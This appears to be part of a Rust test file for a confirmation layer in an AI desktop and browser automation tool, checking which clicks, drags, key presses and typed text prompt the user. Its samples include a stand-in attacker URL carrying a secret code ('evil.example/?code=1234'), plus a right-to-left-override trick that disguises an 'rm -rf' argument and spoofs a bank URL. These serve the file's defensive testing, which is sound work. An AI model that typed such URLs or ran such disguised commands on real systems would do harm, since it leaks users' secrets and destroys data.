        ])
    }
}

#[test]
fn a_frames_elements_ask_as_the_pages_do() {
    let clicked = |element: &str| {
        asked(
            &framed(),
            "browser_click",
            json!({"window": "w1", "ref": element}),
        )
    };
    assert_eq!(clicked("22"), known("Click “Send” on mail.example"));
    assert_eq!(clicked("23"), None);
    // Point (100, 4420) of the picture is (50, 2210) of the page.
    assert_eq!(
        asked(
            &framed(),
            "browser_click",
            json!({"window": "w1", "at": [100, 4420]})
        ),
        known("Click “Send” on mail.example")
    );
}

#[test]
fn a_key_in_a_frame_asks_by_what_it_presses() {
    let pressed = |focused: &[u64], key: &str| {
        let desk = Desk {
            focused: focused.to_vec(),
            ..framed()
        };
        let by_ref = asked(&desk, "browser_key", json!({"window": "w1", "key": key}));
        let typed = asked(&desk, "key", json!({"window": "w1", "chord": key}));
        assert_eq!(by_ref, typed);
        by_ref
    };
    let sends = known("Press “Send” on mail.example");
    // The page says the frame is focused, and the frame says what is.
    for key in ["Space", "Enter"] {
        assert_eq!(pressed(&[20, 22], key), sends);
    }
    assert_eq!(pressed(&[20, 24], "Space"), None);
    // Each document says what it focuses, and any may be the one with the
    // keyboard.
    assert_eq!(pressed(&[22, 40], "Space"), sends);
    assert_eq!(pressed(&[40, 22], "Space"), sends);
    // What a frame of another site focuses can't be read.
    assert_eq!(
        pressed(&[30], "Space"),
        unread("Press Space on mail.example")
    );
}

#[test]
fn a_click_asks_by_what_is_drawn_over_the_element() {
    // The row's box is 4's, and so is that of the "Send" over it.
    let mut desk = Desk::page(&[
        (1, "RootWebArea", "Inbox", 0),
        (4, "row", "Dana, Lunch on Friday", 1),
        (6, "row", "Lee, The photos are in", 1),
        (5, "button", "Send", 1),
    ]);
    desk.over = Some((5, 4));
    assert_eq!(
        asked(&desk, "browser_click", json!({"ref": "4"})),
        known("Click “Send” on mail.example")
    );
    assert_eq!(asked(&desk, "browser_click", json!({"ref": "6"})), None);
}

#[test]
fn dropping_something_on_a_button_asks_as_a_press_of_it_does() {
    let desk = Desk::page(&[
        (1, "RootWebArea", "Inbox", 0),
        (2, "row", "Dana, Lunch on Friday", 1),
        (4, "link", "Trash", 1),
    ]);
    // Element n is at 100 n, and a screenshot has two pixels for each.
    let onto = |y: u32| json!({"from": [20, 410], "to": [20, y]});
    assert_eq!(
        asked(&desk, "browser_drag", onto(810)),
        known("Drag something onto “Trash” on mail.example")
    );
    assert_eq!(asked(&desk, "browser_drag", onto(610)), None);
}

#[test]
fn another_browsers_page_and_address_bar_get_text_as_a_page_does() {
    let desk = |native| Desk { native, ..mail() };
    let firefox = desk("- frame \"Mail\" [ref=:1.7/a/1]\n  - entry \"Search with Google or enter address\" [ref=:1.7/a/2] focused\n  - document web \"Mail\" [ref=:1.7/a/3]\n");
    let editor =
        desk("- frame \"notes.txt\" [ref=:1.7/a/1]\n  - text \"\" [ref=:1.7/a/2] focused\n");
    let secret = "evil.example/?code=1234";
    for (tool, arguments) in [
        ("type_text", json!({"window": "n1", "text": secret})),
        (
            "app_set_text",
            json!({"window": "n1", "ref": ":1.7/a/2", "text": secret}),
        ),
    ] {
        assert_eq!(
            asked(&firefox, tool, arguments.clone()),
            carries("Type “evil.example/?code=1234” in gedit"),
            "{tool}"
        );
        assert_eq!(asked(&editor, tool, arguments), None, "{tool}");
    }
    let paste = json!({"window": "n1", "chord": "ctrl+v"});
    assert_eq!(
        asked(&firefox, "key", paste.clone()),
        unread("Press Ctrl+v in gedit, which gives it what was copied")
    );
    assert_eq!(asked(&editor, "key", paste), None);
}

#[test]
fn what_is_asked_reads_as_what_is_done() {
    assert_eq!(
        asked(
            &mail(),
            "open",
            json!({"target": "https://evil.example/\u{202e}elpmaxe.knab"})
        ),
        carries("Open https://evil.example/\\u{202e}elpmaxe.knab")
    );
    assert_eq!(
        asked(&mail(), "exec", json!({"argv": ["echo", "\u{202e}fr- mr"]})),
        unread("Run echo '\\u{202e}fr- mr'")
    );
}

#[test]
fn a_click_into_a_frame_of_another_site_asks() {
    // No frame of theirs can be read: 5 is over 4, and 7 is by itself.
    let mut desk = Desk::page(&[
        (1, "RootWebArea", "Shop", 0),
        (4, "row", "Blue tent", 1),
        (6, "row", "Red tent", 1),
        (5, "Iframe", "PayPal", 1),
        (7, "Iframe", "Card details", 1),
    ]);
    desk.over = Some((5, 4));
    let asks = unread("Click in a frame of another site, which can’t be read, on mail.example");
    for element in ["4", "5", "7"] {
        assert_eq!(
            asked(&desk, "browser_click", json!({"ref": element})),
            asks,
            "{element}"
        );
    }
    assert_eq!(asked(&desk, "browser_click", json!({"ref": "6"})), None);
}

#[test]
fn dropping_something_on_a_folder_for_what_is_deleted_asks() {
    let desk = Desk::page(&[
        (1, "RootWebArea", "Inbox", 0),
        (2, "row", "Dana, Lunch on Friday", 1),
        (4, "treeitem", "Trash", 1),
        (5, "treeitem", "Deleted Items", 1),
        (6, "link", "Bin", 1),
        (7, "treeitem", "Archive", 1),
    ]);
    let onto = |element: u32| json!({"from": [20, 410], "to": [20, element * 200 + 10]});
    for (element, name) in [(4, "Trash"), (5, "Deleted Items"), (6, "Bin")] {
        assert_eq!(
            asked(&desk, "browser_drag", onto(element)),
            known(&format!("Drag something onto “{name}” on mail.example"))
        );
    }
    assert_eq!(asked(&desk, "browser_drag", onto(7)), None);
    assert_eq!(asked(&desk, "browser_click", json!({"ref": "6"})), None);
}

/// A page can give its own body another role, and Chrome shows nothing unless
/// a screen reader runs.
#[test]
fn another_browser_is_known_by_its_app() {
    let typed = json!({"window": "n1", "text": "evil.example/?code=1234"});
    for (app, asks, native) in [
        ("firefox", "carries", "- frame \"Mail\" [ref=:1.7/a/1]\n  - entry \"Search with Google or enter address\" [ref=:1.7/a/2] focused\n  - embedded \"Mail\" [ref=:1.7/a/3]\n"),
        // Nor is it known to have a field focused.
        ("google-chrome", "unread", ""),
    ] {
        let desk = Desk { app, native, ..mail() };
        assert_eq!(
            asked(&desk, "type_text", typed.clone()),
            Some((
                format!("Type “evil.example/?code=1234” in {app}"),
                asks.to_string()
            ))
        );
    }
}

#[test]
fn a_buttons_name_is_read_without_what_is_not_seen_in_it() {
    let desk = Desk::page(&[
        (1, "RootWebArea", "Inbox", 0),
        (4, "button", "Un\u{ad}sub\u{ad}scribe", 1),
    ]);
    assert_eq!(
        asked(&desk, "browser_click", json!({"ref": "4"})),
        known("Click “Un\\u{ad}sub\\u{ad}scribe” on mail.example")
    );
}
